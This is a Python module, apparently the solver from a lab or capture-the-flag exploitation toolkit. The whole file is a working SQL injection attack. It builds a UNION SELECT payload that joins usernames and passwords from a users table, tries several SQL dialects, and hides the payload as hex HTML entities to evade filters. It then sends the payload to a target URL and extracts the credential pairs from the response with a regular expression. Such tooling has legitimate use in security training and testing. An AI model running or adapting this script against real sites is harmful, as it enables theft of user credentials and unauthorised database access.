from __future__ import annotations

import argparse
import re
from typing import Any, Callable

from ..client import Target, base_parser
from .dialects import CANDIDATES

SEP = "~"
_CRED = re.compile(r"([A-Za-z0-9]+)" + re.escape(SEP) + r"([A-Za-z0-9]+)")

Send = Callable[[Target, str], Any]


def hex_entities(s: str) -> str:
    return "".join(f"&#x{ord(c):x};" for c in s)


def arg_parser() -> argparse.ArgumentParser:
    return argparse.ArgumentParser(parents=[base_parser()])


def solve(args: argparse.Namespace, send: Send) -> list[tuple[str, str]]:
    with Target.from_url(args.url, session=args.session) as target:
        for dialect in CANDIDATES:
            expr = dialect.concat("username", f"'{SEP}'", "password")
            payload = f"1 UNION SELECT {expr} FROM users{dialect.comment}"
            resp = send(target, hex_entities(payload))
            creds = _CRED.findall(resp.text)
            if resp.status_code == 200 and creds:
                return creds
    return []
